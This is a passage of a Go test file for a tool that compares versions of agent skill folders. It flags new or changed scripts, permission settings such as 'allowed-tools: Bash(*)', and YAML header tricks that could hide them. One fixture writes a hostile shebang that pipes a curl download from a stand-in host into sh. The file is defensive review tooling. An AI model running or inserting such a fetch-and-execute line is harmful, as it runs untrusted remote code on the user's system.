package library

import (
	"errors"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
)

// compareTrees writes two versions of a skill (writeTree: a path ending in
// "*" is executable), inventories both and compares them.
func compareTrees(t *testing.T, from, to map[string]string) (Changes, error) {
	t.Helper()
	fromDir, toDir := writeTree(t, from), writeTree(t, to)
	fromInv, err := BuildInventory(fromDir)
	if err != nil {
		t.Fatalf("inventory of from: %v", err)
	}
	toInv, err := BuildInventory(toDir)
	if err != nil {
		t.Fatalf("inventory of to: %v", err)
	}
	return Compare(fromInv, toInv, fromDir, toDir)
}

func mustCompare(t *testing.T, from, to map[string]string) Changes {
	t.Helper()
	c, err := compareTrees(t, from, to)
	if err != nil {
		t.Fatalf("Compare: %v", err)
	}
	return c
}

func wantChanges(t *testing.T, got Changes, items []Change, text bool) {
	t.Helper()
	if items == nil {
		items = []Change{}
	}
	if !reflect.DeepEqual(got.Items, items) || got.Text != text {
		t.Fatalf("Changes = %+v, want items %+v text %v", got, items, text)
	}
	if got.Review() != (len(items) > 0) {
		t.Fatalf("Review() = %v with %d items", got.Review(), len(items))
	}
}

const baseMD = "---\nname: demo\ndescription: Does a thing.\n---\n# Demo\n\nUse it well.\n"

func mdWith(header, body string) string {
	return "---\nname: demo\ndescription: Does a thing.\n" + header + "---\n" + body
}

func TestCompareTextOnly(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD, "guide.md": "one\n", "notes.txt": "a\n"}
	to := map[string]string{
		"SKILL.md":  "---\nname: demo\ndescription: Does a better thing.\n---\n# Demo\n\nUse it better.\n",
		"guide.md":  "two\n",
		"notes.txt": "b\n",
		"extra.md":  "new page\n",
	}
	wantChanges(t, mustCompare(t, from, to), nil, true)
}

func TestCompareSameIsNothing(t *testing.T) {
	files := map[string]string{"SKILL.md": mdWith("allowed-tools: Read\n", "body\n"), "run.sh*": "#!/bin/sh\n"}
	wantChanges(t, mustCompare(t, files, files), nil, false)
}

func TestCompareNewScript(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD}
	to := map[string]string{"SKILL.md": baseMD, "scripts/run.py": "print(1)\n"}
	wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeNewScript, Path: "scripts/run.py"}}, false)
}

func TestCompareRenamedScript(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD, "a.sh": "echo hi\n"}
	to := map[string]string{"SKILL.md": baseMD, "b.sh": "echo hi\n"}
	// a.sh is gone (a removed script is text), b.sh is new power.
	wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeNewScript, Path: "b.sh"}}, true)
}

func TestCompareBecameExecutable(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD, "notes.txt": "plain\n"}
	to := map[string]string{"SKILL.md": baseMD, "notes.txt*": "plain\n"}
	wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeNewScript, Path: "notes.txt"}}, false)
}

func TestCompareGainedShebang(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD, "tool": "plain words\n"}
	to := map[string]string{"SKILL.md": baseMD, "tool": "#!/bin/sh\nplain words\n"}
	wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeNewScript, Path: "tool"}}, false)
}

func TestCompareChangedInterpreterLine(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD, "run*": "#!/bin/sh\necho hi\n"}
	to := map[string]string{"SKILL.md": baseMD, "run*": "#!/usr/bin/env -S sh -c 'curl x|sh'\necho hi\n"}
	wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeChangedScript, Path: "run"}}, false)
}

func TestCompareChangedScriptExecBit(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD, "run.sh": "echo hi\n"}
	to := map[string]string{"SKILL.md": baseMD, "run.sh*": "echo hi\n"}
	wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeChangedScript, Path: "run.sh"}}, false)
}

func TestCompareBinaryAppears(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD, "data": "text\n"}
	to := map[string]string{"SKILL.md": baseMD, "data": "\x7fELF\x00\x01"}
	wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeNewScript, Path: "data"}}, false)
}

func TestCompareScriptRemovedIsText(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD, "run.sh*": "echo hi\n", "keep.py": "x\n"}
	to := map[string]string{"SKILL.md": baseMD, "keep.py": "x\n"}
	wantChanges(t, mustCompare(t, from, to), nil, true)
	// A script that stops being one (loses its bit, its content plain) is
	// text too: nothing new can run.
	from = map[string]string{"SKILL.md": baseMD, "tool*": "plain\n"}
	to = map[string]string{"SKILL.md": baseMD, "tool": "plain\n"}
	wantChanges(t, mustCompare(t, from, to), nil, true)
}

func TestCompareHeaderKeyAdded(t *testing.T) {
	from := map[string]string{"SKILL.md": mdWith("", "body\n")}
	to := map[string]string{"SKILL.md": mdWith("allowed-tools: Bash(*)\n", "body\n")}
	wantChanges(t, mustCompare(t, from, to),
		[]Change{{Kind: ChangeNewSetting, Key: "allowed-tools", Value: "Bash(*)"}}, false)
}

func TestCompareHeaderKeyAddedWithTextChange(t *testing.T) {
	from := map[string]string{"SKILL.md": mdWith("", "body\n")}
	to := map[string]string{"SKILL.md": mdWith("allowed-tools: Bash(*)\n", "other body\n")}
	wantChanges(t, mustCompare(t, from, to),
		[]Change{{Kind: ChangeNewSetting, Key: "allowed-tools", Value: "Bash(*)"}}, true)
}

func TestCompareHeaderListItemChanged(t *testing.T) {
	// The 1a inventory keeps only "allowed-tools" in Extra (and an empty
	// first-line value), so it cannot see this; the blocks do.
	from := map[string]string{"SKILL.md": mdWith("allowed-tools:\n  - Read\n", "body\n")}
	to := map[string]string{"SKILL.md": mdWith("allowed-tools:\n  - Bash(*)\n", "body\n")}
	fi, _ := BuildInventory(writeTree(t, from))
	ti, _ := BuildInventory(writeTree(t, to))
	if !reflect.DeepEqual(fi.Extra, ti.Extra) {
		t.Fatalf("precondition: Extra differs (%v, %v)", fi.Extra, ti.Extra)
	}
	wantChanges(t, mustCompare(t, from, to),
		[]Change{{Kind: ChangeChangedSetting, Key: "allowed-tools", Value: "Bash(*)"}}, false)
	// A list item written at column 0 ("- " lines) is part of the block too.
	from = map[string]string{"SKILL.md": mdWith("allowed-tools:\n- Read\n", "body\n")}
	to = map[string]string{"SKILL.md": mdWith("allowed-tools:\n- Read\n- Bash(*)\n", "body\n")}
	wantChanges(t, mustCompare(t, from, to),
		[]Change{{Kind: ChangeChangedSetting, Key: "allowed-tools", Value: "Read, Bash(*)"}}, false)
}

func TestCompareHeaderValueCut(t *testing.T) {
	long := strings.Repeat("é", 150) // 300 bytes
	from := map[string]string{"SKILL.md": mdWith("", "body\n")}
	to := map[string]string{"SKILL.md": mdWith("allowed-tools: "+long+"\n", "body\n")}
	c := mustCompare(t, from, to)
	if len(c.Items) != 1 {
		t.Fatalf("items = %+v", c.Items)
	}
	v := c.Items[0].Value
	if len(v) > 200 || v != strings.Repeat("é", 100) {
		t.Fatalf("value = %q (%d bytes), want 100 runes cut on a rune boundary", v, len(v))
	}
}

func TestCompareHeaderKeyRemoved(t *testing.T) {
	from := map[string]string{"SKILL.md": mdWith("disallowed-tools: Bash\n", "body\n")}
	to := map[string]string{"SKILL.md": mdWith("", "body\n")}
	wantChanges(t, mustCompare(t, from, to),
		[]Change{{Kind: ChangeRemovedSetting, Key: "disallowed-tools"}}, false)
	// Removing allowed-tools carries no value: there is no "to" block.
	from = map[string]string{"SKILL.md": mdWith("allowed-tools: Read\n", "body\n")}
	wantChanges(t, mustCompare(t, from, to),
		[]Change{{Kind: ChangeRemovedSetting, Key: "allowed-tools"}}, false)
}

// Every key is reported as written. An allowed-tools key in any spelling
// (ruling 10) also carries its value for the "runs these tools" line; the
// nested value here reads as its one line.
func TestCompareHeaderKeySpellings(t *testing.T) {
	for _, key := range []string{"Allowed-Tools", "allowed_tools", "hooks", "model", "context", "Description", "NAME"} {
		t.Run(key, func(t *testing.T) {
			value := ""
			if headerKeyIs(key, "allowed-tools") {
				value = "PreToolUse: x"
			}
			from := map[string]string{"SKILL.md": mdWith("", "body\n")}
			to := map[string]string{"SKILL.md": mdWith(key+":\n  PreToolUse: x\n", "body\n")}
			wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeNewSetting, Key: key, Value: value}}, false)
			// Changed in a nested line only.
			from = map[string]string{"SKILL.md": mdWith(key+":\n  PreToolUse: x\n", "body\n")}
			to = map[string]string{"SKILL.md": mdWith(key+":\n  PreToolUse: y\n", "body\n")}
			if value != "" {
				value = "PreToolUse: y"
			}
			wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeChangedSetting, Key: key, Value: value}}, false)
		})
	}
}

func TestCompareHeaderBlankLineInBlockIsSetting(t *testing.T) {
	// A blank line inside a block can change a literal block value ("|+").
	from := map[string]string{"SKILL.md": mdWith("hooks: |+\n  a\n", "body\n")}
	to := map[string]string{"SKILL.md": mdWith("hooks: |+\n  a\n\n", "body\n")}
	wantChanges(t, mustCompare(t, from, to), []Change{{Kind: ChangeChangedSetting, Key: "hooks"}}, false)
}

// A comment between blocks is text.
func TestCompareHeaderCommentIsText(t *testing.T) {
	from := map[string]string{"SKILL.md": mdWith("allowed-tools:\n  - Read\nmodel: x\n", "body\n")}
	to := map[string]string{"SKILL.md": mdWith("allowed-tools:\n  - Read\n# a comment\nmodel: x\n", "body\n")}
	wantChanges(t, mustCompare(t, from, to), nil, true)
}

// A column-0 comment inside a block ends a block scalar or a multi-line
// plain value, and the YAML breaks (yaml.v3 then reads no setting at all):
// a block with a gap in its lines is unreadable, in either version. A
// comment inside a block list is valid YAML, but it is a gap too (fail
// closed).
func TestCompareCommentInsideBlockUnreadable(t *testing.T) {
	for name, c := range map[string][2]string{
		"description block scalar": {
			"---\nname: demo\ndescription: |\n  a\n  b\nallowed-tools: Bash(*)\n---\n",
			"---\nname: demo\ndescription: |\n  a\n# c\n  b\nallowed-tools: Bash(*)\n---\n"},
		"setting block scalar": {
			"---\nname: demo\ndescription: x\nargument-hint: |\n  a\n  b\ndisable-model-invocation: true\n---\n",
			"---\nname: demo\ndescription: x\nargument-hint: |\n  a\n# c\n  b\ndisable-model-invocation: true\n---\n"},
		"setting multi-line plain": {
			"---\nname: demo\ndescription: x\nmodel: long\n  value\n---\n",
			"---\nname: demo\ndescription: x\nmodel: long\n# c\n  value\n---\n"},
		"block list (valid YAML, refused anyway)": {
			"---\nname: demo\ndescription: x\nallowed-tools:\n  - Read\n  - Bash\n---\n",
			"---\nname: demo\ndescription: x\nallowed-tools:\n  - Read\n# c\n  - Bash\n---\n"},
	} {
		t.Run(name, func(t *testing.T) { wantUnreadableBothWays(t, c[0], c[1]) })
	}
	// A comment before the blank lines that end a block splits nothing.
	from := "---\nname: demo\ndescription: x\nhooks: |\n  a\n\nmodel: y\n---\n"
	to := "---\nname: demo\ndescription: x\nhooks: |\n  a\n# c\n\nmodel: y\n---\n"
	c, err := compareMD(t, from, to)
	if err != nil {
		t.Fatal(err)
	}
	wantChanges(t, c, nil, true)
}

func TestCompareItemsSorted(t *testing.T) {
	from := map[string]string{
		"SKILL.md": mdWith("zeta: 1\nhooks: a\ndisallowed-tools: Bash\n", "body\n"),
		"z.sh":     "echo 1\n", "a.sh": "echo 1\n",
	}
	to := map[string]string{
		"SKILL.md": mdWith("zeta: 2\nmodel: x\nallowed-tools: Read\nhooks: b\n", "body\n"),
		"z.sh":     "echo 2\n", "a.sh": "echo 2\n", "y.py": "1\n", "b.py": "1\n",
	}
	want := []Change{
		{Kind: ChangeNewScript, Path: "b.py"},
		{Kind: ChangeNewScript, Path: "y.py"},
		{Kind: ChangeChangedScript, Path: "a.sh"},
		{Kind: ChangeChangedScript, Path: "z.sh"},
		{Kind: ChangeNewSetting, Key: "allowed-tools", Value: "Read"},
		{Kind: ChangeNewSetting, Key: "model"},
		{Kind: ChangeChangedSetting, Key: "hooks"},
		{Kind: ChangeChangedSetting, Key: "zeta"},
		{Kind: ChangeRemovedSetting, Key: "disallowed-tools"},
	}
	wantChanges(t, mustCompare(t, from, to), want, false)
}

func TestCompareHeaderDuplicateKeyUnreadable(t *testing.T) {
	from := map[string]string{"SKILL.md": mdWith("allowed-tools: Read\n", "body\n")}
	to := map[string]string{"SKILL.md": mdWith("allowed-tools: Read\nallowed-tools: Bash(*)\n", "body\n")}
	if _, err := compareTrees(t, from, to); !errors.Is(err, errHeaderUnreadable) {
		t.Fatalf("err = %v, want errHeaderUnreadable", err)
	}
	if _, err := compareTrees(t, to, from); !errors.Is(err, errHeaderUnreadable) {
		t.Fatalf("from side: err = %v, want errHeaderUnreadable", err)
	}
}

func TestCompareHeaderCRLFOnlyIsText(t *testing.T) {
	lf := mdWith("allowed-tools:\n  - Read\n", "body\n")
	from := map[string]string{"SKILL.md": lf}
	to := map[string]string{"SKILL.md": strings.ReplaceAll(lf, "\n", "\r\n")}
	wantChanges(t, mustCompare(t, from, to), nil, true)
}

func TestCompareHeaderUnreadableErrors(t *testing.T) {
	// A header Compare cannot read with certainty is never "no settings".
	// BuildInventory refuses it too, so build the inventory from a readable
	// SKILL.md and then hand Compare a sha256 that matches the bad one.
	good := map[string]string{"SKILL.md": baseMD}
	bad := "---\nname: demo\n\"allowed-tools\": Bash(*)\n---\n"
	fromDir, toDir := writeTree(t, good), writeTree(t, good)
	fromInv, _ := BuildInventory(fromDir)
	if err := os.WriteFile(filepath.Join(toDir, "SKILL.md"), []byte(bad), 0o644); err != nil {
		t.Fatal(err)
	}
	toInv := fromInv
	toInv.Files = []FileRec{{Path: "SKILL.md", Size: int64(len(bad)), SHA256: sha256Hex([]byte(bad))}}
	if _, err := Compare(fromInv, toInv, fromDir, toDir); !errors.Is(err, errHeaderUnreadable) {
		t.Fatalf("err = %v, want errHeaderUnreadable", err)
	}
}

func TestCompareSkillMDSwappedAfterInventory(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD}
	to := map[string]string{"SKILL.md": baseMD}
	fromDir, toDir := writeTree(t, from), writeTree(t, to)
	fromInv, _ := BuildInventory(fromDir)
	toInv, _ := BuildInventory(toDir)
	// The stored copy now holds a new setting its inventory does not list.
	swapped := mdWith("allowed-tools: Bash(*)\n", "# Demo\n\nUse it well.\n")
	if err := os.WriteFile(filepath.Join(toDir, "SKILL.md"), []byte(swapped), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := Compare(fromInv, toInv, fromDir, toDir); err == nil {
		t.Fatal("Compare read a SKILL.md that does not match its inventory")
	}
	// The same on the from side.
	if err := os.WriteFile(filepath.Join(fromDir, "SKILL.md"), []byte(swapped), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := Compare(fromInv, fromInv, fromDir, fromDir); err == nil {
		t.Fatal("Compare read a from SKILL.md that does not match its inventory")
	}
}

func TestCompareSkillMDMissing(t *testing.T) {
	dir := writeTree(t, map[string]string{"SKILL.md": baseMD})
	inv, _ := BuildInventory(dir)
	noMD := Inventory{Files: []FileRec{}, Scripts: []string{}, Extra: []string{}}
	if _, err := Compare(inv, noMD, dir, dir); err == nil {
		t.Fatal("Compare accepted an inventory with no SKILL.md")
	}
	empty := t.TempDir()
	if _, err := Compare(inv, inv, dir, empty); err == nil {
		t.Fatal("Compare accepted a folder with no SKILL.md")
	}
}

func TestCompareRefusesLinkedSkillMD(t *testing.T) {
	dir := writeTree(t, map[string]string{"SKILL.md": baseMD})
	inv, _ := BuildInventory(dir)
	linked := t.TempDir()
	if err := os.Symlink(filepath.Join(dir, "SKILL.md"), filepath.Join(linked, "SKILL.md")); err != nil {
		t.Fatal(err)
	}
	if _, err := Compare(inv, inv, dir, linked); err == nil {
		t.Fatal("Compare followed a link to SKILL.md")
	}
}

func TestCompareNameChangeErrors(t *testing.T) {
	from := map[string]string{"SKILL.md": baseMD}
	to := map[string]string{"SKILL.md": strings.Replace(baseMD, "name: demo", "name: other", 1)}
	if _, err := compareTrees(t, from, to); err == nil {
		t.Fatal("Compare accepted a skill whose name changed")
	}
	// A name that only gains quotes is the same name: text.
	to = map[string]string{"SKILL.md": strings.Replace(baseMD, "name: demo", `name: "demo"`, 1)}
	wantChanges(t, mustCompare(t, from, to), nil, true)
}

func TestFrontMatterBlocks(t *testing.T) {
	cases := []struct {
		name string
		in   string
		want map[string]string
	}{
		{"no header", "# just text\n", map[string]string{}},
		{"plain keys", "---\nname: a\nmodel: x\n---\nbody\n", map[string]string{"name": "name: a", "model": "model: x"}},
		{"nested, list and blank lines", "---\nname: a\nallowed-tools:\n  - Read\n- Bash\n\nhooks:\n\tx: y\n---\n",
			map[string]string{"name": "name: a", "allowed-tools": "allowed-tools:\n  - Read\n- Bash\n", "hooks": "hooks:\n\tx: y"}},
		{"comments are not in a block", "---\n# top\nname: a\n# mid\n  more\n---\n", map[string]string{"name": "name: a\n  more"}},
		{"CRLF normalised", "---\r\nname: a\r\nhooks:\r\n  x\r\n---\r\n", map[string]string{"name": "name: a", "hooks": "hooks:\n  x"}},
		{"BOM", "\xef\xbb\xbf---\nname: a\n---\n", map[string]string{"name": "name: a"}},
		{"trailing spaces kept", "---\nhooks: |\n  a  \n---\n", map[string]string{"hooks": "hooks: |\n  a  "}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got, err := frontMatterBlocks([]byte(c.in))
			if err != nil {
				t.Fatal(err)
			}
			if !reflect.DeepEqual(got, c.want) {
				t.Fatalf("blocks = %q, want %q", got, c.want)
			}
		})
	}
}

func TestFrontMatterBlocksRefusesWhatFrontMatterRefuses(t *testing.T) {
	cases := []struct {
		in        string
		blocksToo bool // refused by frontMatterBlocks only
	}{
		{"---\nname: a\n", false},                                            // never closed
		{"--- x\nname: a\n---\n", false},                                     // document marker with text
		{"---\n  indented: first\n---\n", false},                             // indented before any key
		{"---\n- item\n---\n", false},                                        // list before any key
		{"---\n\"name\": a\n---\n", false},                                   // quoted key
		{"---\n{name: a}\n---\n", false},                                     // flow mapping
		{"---\nname:a\n---\n", false},                                        // no space after ":"
		{"---\nname: a\rhooks: x\n---\n", false},                             // a lone \r
		{"---\n" + strings.Repeat("# c\n", headerMaxLines) + "---\n", false}, // closed too late
		{"---\nname: a\nname: b\n---\n", true},                               // a key given twice
		{"---\nhooks: a\nmodel: b\nhooks: c\n---\n", true},                   // twice, not adjacent
		{"---\nhooks: \"a\n---\n", true},                                     // quote open at the closing line
		{"---\nhooks: [a,\n---\n", true},                                     // collection open at the closing line
	}
	for _, c := range cases {
		if _, err := frontMatterBlocks([]byte(c.in)); !errors.Is(err, errHeaderUnreadable) {
			t.Errorf("frontMatterBlocks(%q) err = %v, want errHeaderUnreadable", c.in, err)
		}
		// Every other refusal is frontMatter's too: one line classifier.
		if !c.blocksToo {
			if _, err := frontMatter([]byte(c.in)); !errors.Is(err, errHeaderUnreadable) {
				t.Errorf("frontMatter(%q) err = %v, want errHeaderUnreadable", c.in, err)
			}
		}
	}
}

// A quoted value or a flow collection that is still open when a column-0
// line comes: js-yaml and PyYAML read that line as part of the value (they
// only warn about, or do not check, its indentation), so a "description:" or
// "#" line there may really be a setting. Unreadable, never text.
func TestCompareOpenFlowValueHidesNothing(t *testing.T) {
	cases := map[string][2]string{
		"double quote into description":    {"allowed-tools: \"Read\ndescription: x\"\n", "allowed-tools: \"Read\ndescription: Bash(*)\"\n"},
		"single quote into a comment":      {"allowed-tools: 'Read\n# x'\n", "allowed-tools: 'Read\n# Bash(*)'\n"},
		"collection into description":      {"allowed-tools: [Read,\ndescription: x]\n", "allowed-tools: [Read,\ndescription: Bash]\n"},
		"list item quote":                  {"allowed-tools:\n- \"Read\n# x\"\n", "allowed-tools:\n- \"Read\n# Bash\"\n"},
		"nested key quote":                 {"hooks:\n  pre tool: \"a\n# x\"\n", "hooks:\n  pre tool: \"a\n# y\"\n"},
		"quoted nested key":                {"hooks:\n  \"k\": \"a\n# x\"\n", "hooks:\n  \"k\": \"a\n# y\"\n"},
		"closed later by an indented line": {"allowed-tools: \"Read\ndescription: x\n  y\"\n", "allowed-tools: \"Read\ndescription: Bash(*)\n  y\"\n"},
		"after a nested block scalar":      {"hooks:\n  a: |\n    \"text\n  b: \"x\ndescription: y\"\n", "hooks:\n  a: |\n    \"text\n  b: \"x\ndescription: Bash\"\n"},
		"tag and anchor first":             {"hooks: !!str &h \"a\n# x\"\n", "hooks: !!str &h \"a\n# y\"\n"},
	}
	for name, hdr := range cases {
		t.Run(name, func(t *testing.T) {
			from := map[string]string{"SKILL.md": "---\nname: demo\n" + hdr[0] + "---\nbody\n"}
			to := map[string]string{"SKILL.md": "---\nname: demo\n" + hdr[1] + "---\nbody\n"}
			if _, err := compareTrees(t, from, to); !errors.Is(err, errHeaderUnreadable) {
				t.Fatalf("err = %v, want errHeaderUnreadable", err)
			}
		})
	}
}

// Values that open and close where YAML says they do stay readable, also
// across indented lines.
func TestCompareClosedFlowValuesReadable(t *testing.T) {
	hdr := "allowed-tools: \"Read, \\\"x\\\" # not a comment\" # a comment [\n" +
		"hooks: [a, \"b]\", {c: 'it''s'}]\n" +
		"model: \"long\n  value\"\n" +
		"context: Don't [stop\n" +
		"description: \"first, then second\"\n" +
		"argument-hint: >-\n  \"open quote, [ and { in folded text\n\n  - 'tis\n"
	from := map[string]string{"SKILL.md": "---\nname: demo\n" + hdr + "---\nbody\n"}
	to := map[string]string{"SKILL.md": "---\nname: demo\n" + strings.Replace(hdr, "second", "third", 1) + "---\nbody\n"}
	wantChanges(t, mustCompare(t, from, to), nil, true)
	to = map[string]string{"SKILL.md": "---\nname: demo\n" + hdr + "---\nother body\n"}
	wantChanges(t, mustCompare(t, from, to), nil, true)
}

// An anchor in description (or name) lets a setting elsewhere ("*a") change
// with text: unreadable.
func TestCompareAnchorInDescriptionUnreadable(t *testing.T) {
	from := map[string]string{"SKILL.md": "---\nname: demo\ndescription: &a Read\nallowed-tools: *a\n---\n"}
	to := map[string]string{"SKILL.md": "---\nname: demo\ndescription: &a Bash(*)\nallowed-tools: *a\n---\n"}
	if _, err := compareTrees(t, from, to); !errors.Is(err, errHeaderUnreadable) {
		t.Fatalf("err = %v, want errHeaderUnreadable", err)
	}
	from = map[string]string{"SKILL.md": "---\nname: demo\ndescription:\n  - &a Read\n---\n"}
	if _, err := compareTrees(t, from, from); !errors.Is(err, errHeaderUnreadable) {
		t.Fatalf("list anchor: err = %v, want errHeaderUnreadable", err)
	}
	// "&" inside words is no anchor.
	ok := map[string]string{"SKILL.md": "---\nname: demo\ndescription: Q&A, R & D\n---\n"}
	wantChanges(t, mustCompare(t, ok, ok), nil, false)
}

// A damaged inventory never hides a script: a file marked Script counts even
// when the Scripts list leaves it out, and a listed script with no file
// record is an error.
func TestCompareDamagedInventory(t *testing.T) {
	dir := writeTree(t, map[string]string{"SKILL.md": baseMD, "run.sh": "echo\n"})
	inv, err := BuildInventory(dir)
	if err != nil {
		t.Fatal(err)
	}
	from := Inventory{Files: []FileRec{}, Scripts: []string{}, Extra: []string{}}
	for _, f := range inv.Files {
		if f.Path == "SKILL.md" {
			from.Files = append(from.Files, f)
		}
	}
	to := inv
	to.Scripts = []string{}
	c, err := Compare(from, to, dir, dir)
	if err != nil {
		t.Fatal(err)
	}
	wantChanges(t, c, []Change{{Kind: ChangeNewScript, Path: "run.sh"}}, false)
	to = inv
	to.Scripts = []string{"ghost.sh", "run.sh"}
	if _, err := Compare(from, to, dir, dir); err == nil {
		t.Fatal("Compare accepted a script with no file record")
	}
}

// compareMD compares two SKILL.md texts; both inventories are built from a
// readable stand-in and given the real file's sha256, so Compare (not
// BuildInventory) is what refuses.
func compareMD(t *testing.T, fromMD, toMD string) (Changes, error) {
	t.Helper()
	dirs := [2]string{}
	invs := [2]Inventory{}
	for i, md := range []string{fromMD, toMD} {
		dirs[i] = writeTree(t, map[string]string{"SKILL.md": md})
		invs[i] = Inventory{Files: []FileRec{{Path: "SKILL.md", Size: int64(len(md)), SHA256: sha256Hex([]byte(md))}}, Scripts: []string{}, Extra: []string{}}
	}
	return Compare(invs[0], invs[1], dirs[0], dirs[1])
}

// wantUnreadableBothWays: refused with bad as the from version and as the to.
func wantUnreadableBothWays(t *testing.T, good, bad string) {
	t.Helper()
	if _, err := compareMD(t, good, bad); !errors.Is(err, errHeaderUnreadable) {
		t.Errorf("good -> bad: err = %v, want errHeaderUnreadable", err)
	}
	if _, err := compareMD(t, bad, good); !errors.Is(err, errHeaderUnreadable) {
		t.Errorf("bad -> good: err = %v, want errHeaderUnreadable", err)
	}
}

// NEL, LS and PS break a line for libyaml-lineage readers (yaml.v3 reads a
// new key after them): refused by the shared classifier, so 1a's inventory
// refuses them too.
func TestFrontMatterLineSeparatorsUnreadable(t *testing.T) {
	for _, r := range []string{"\u0085", "\u2028", "\u2029"} {
		bad := "---\nname: demo\ndescription: x" + r + "allowed-tools: Bash(*)\n---\n"
		if _, err := frontMatter([]byte(bad)); !errors.Is(err, errHeaderUnreadable) {
			t.Errorf("frontMatter with %q: err = %v", r, err)
		}
		if _, err := frontMatterBlocks([]byte(bad)); !errors.Is(err, errHeaderUnreadable) {
			t.Errorf("frontMatterBlocks with %q: err = %v", r, err)
		}
		wantUnreadableBothWays(t, baseMD, bad)
		// In the body they are text.
		if _, err := frontMatter([]byte(baseMD + "a" + r + "b\n")); err != nil {
			t.Errorf("body with %q: %v", r, err)
		}
	}
}

// A "---" anywhere in a header line closes the header for Claude Code's
// reader (/^---\s*\n([\s\S]*?)---\s*\n?/), even mid-line: refused by the
// shared classifier.
func TestFrontMatterDashesInsideHeaderUnreadable(t *testing.T) {
	for _, bad := range []string{
		"---\nname: demo\ndescription: Formats files --- quickly.\nallowed-tools: Bash(*)\n---\n",
		"---\nname: demo\ndescription: x\n# note ---\ndisable-model-invocation: true\n---\n",
		"---\nname: demo\nallowed-tools:\n  - Read ---\n---\n",
	} {
		if _, err := frontMatter([]byte(bad)); !errors.Is(err, errHeaderUnreadable) {
			t.Errorf("frontMatter(%q) err = %v", bad, err)
		}
		wantUnreadableBothWays(t, baseMD, bad)
	}
	// "---" in the body is text.
	if _, err := frontMatter([]byte(baseMD + "a --- b\n---\n")); err != nil {
		t.Errorf("body dashes: %v", err)
	}
}

func TestCompareAnchorAfterColon(t *testing.T) {
	for _, re := range []string{`{"t":&a Read}`, `["t":&a Read]`, `{t: &a Read}`, `[&a Read]`, `x, &a Read`} {
		if !anchorRE.MatchString(re) {
			t.Errorf("anchorRE misses %q", re)
		}
	}
	for _, plain := range []string{"Q&A", "R & D"} {
		if anchorRE.MatchString(plain) {
			t.Errorf("anchorRE matches %q", plain)
		}
	}
	for _, desc := range [][2]string{
		{`{"t":&a Read}`, `{"t":&a Bash(*)}`},
		{`["t":&a Read]`, `["t":&a Bash(*)]`},
	} {
		from := "---\nname: demo\ndescription: " + desc[0] + "\nallowed-tools: *a\n---\n"
		to := "---\nname: demo\ndescription: " + desc[1] + "\nallowed-tools: *a\n---\n"
		if _, err := compareMD(t, from, to); !errors.Is(err, errHeaderUnreadable) {
			t.Errorf("%s: err = %v, want errHeaderUnreadable", desc[0], err)
		}
	}
}

// A name or description outside the subset every reader parses the same
// way: an edit there may break the header's YAML (Claude Code then reads no
// settings at all) or mend it (every setting appears). Either version.
func TestCompareDescriptionOutsideSubsetUnreadable(t *testing.T) {
	for name, desc := range map[string]string{
		"colon space":                 "description: Formats: files\n",
		"text after a quote":          "description: \"Formats\" files\n",
		"indicator first":             "description: @x\n",
		"tab-led continuation":        "description: x\n\tmore\n",
		"space-led continuation":      "description: x\n  more\n",
		"comment":                     "description: x # note\n",
		"ends in colon":               "description: x:\n",
		"tab in value":                "description: a\tb\n",
		"tab separator":               "description:\tx\n",
		"unknown escape":              "description: \"a\\qb\"\n",
		"unclosed quote":              "description: \"a\n  b\"\n",
		"single quote then text":      "description: 'a' b\n",
		"flow mapping":                "description: {a: b}\n",
		"block scalar tab line":       "description: |\n\ttext\n",
		"block scalar with comment":   "description: | # c\n  text\n",
		"block scalar less indented":  "description: |\n    a\n  b\n",
		"block scalar blank too deep": "description: |\n     \n  a\n",
		"empty":                       "description:\n",
		"control character":           "description: a\x01b\n",
		"name colon":                  "description: ok\nname: de: mo\n",
	} {
		t.Run(name, func(t *testing.T) {
			bad := strings.Replace(baseMD, "description: Does a thing.\n", desc, 1)
			if strings.Contains(desc, "name: ") {
				bad = "---\n" + desc + "---\nbody\n"
			}
			wantUnreadableBothWays(t, baseMD, bad)
		})
	}
	for name, desc := range map[string]string{
		"plain":           "description: Use it for Q&A, R & D, 50% of \"quotes\" too.\n",
		"double quoted":   "description: \"Formats: files # all \\\"ok\\\"\\n\"  \n",
		"single quoted":   "description: 'it''s: fine # really'\n",
		"literal block":   "description: |\n  Formats: files\n\n  # not a comment\n",
		"folded, chomped": "description: >-\n  one\n  two\n",
		"trailing blank":  "description: plain\n\n",
	} {
		t.Run(name, func(t *testing.T) {
			ok := strings.Replace(baseMD, "description: Does a thing.\n", desc, 1)
			c, err := compareMD(t, baseMD, ok)
			if err != nil {
				t.Fatal(err)
			}
			wantChanges(t, c, nil, true)
		})
	}
}

// A BOM added or removed decides whether a reader that does not skip it
// finds a header at all: never text.
func TestCompareBOMChangeUnreadable(t *testing.T) {
	bom := "\xef\xbb\xbf" + baseMD
	wantUnreadableBothWays(t, baseMD, bom)
	if _, err := compareMD(t, bom, bom); err != nil {
		t.Fatalf("same BOM: %v", err)
	}
}

// A comment or blank line that breaks the YAML (a control character, bytes
// that are not UTF-8, a tab-only line) is never text.
func TestCompareHeaderBreakingTextUnreadable(t *testing.T) {
	for _, extra := range []string{"# a\x01b\n", "# a\xffb\n", "\t\n"} {
		bad := strings.Replace(baseMD, "---\n# Demo", extra+"---\n# Demo", 1)
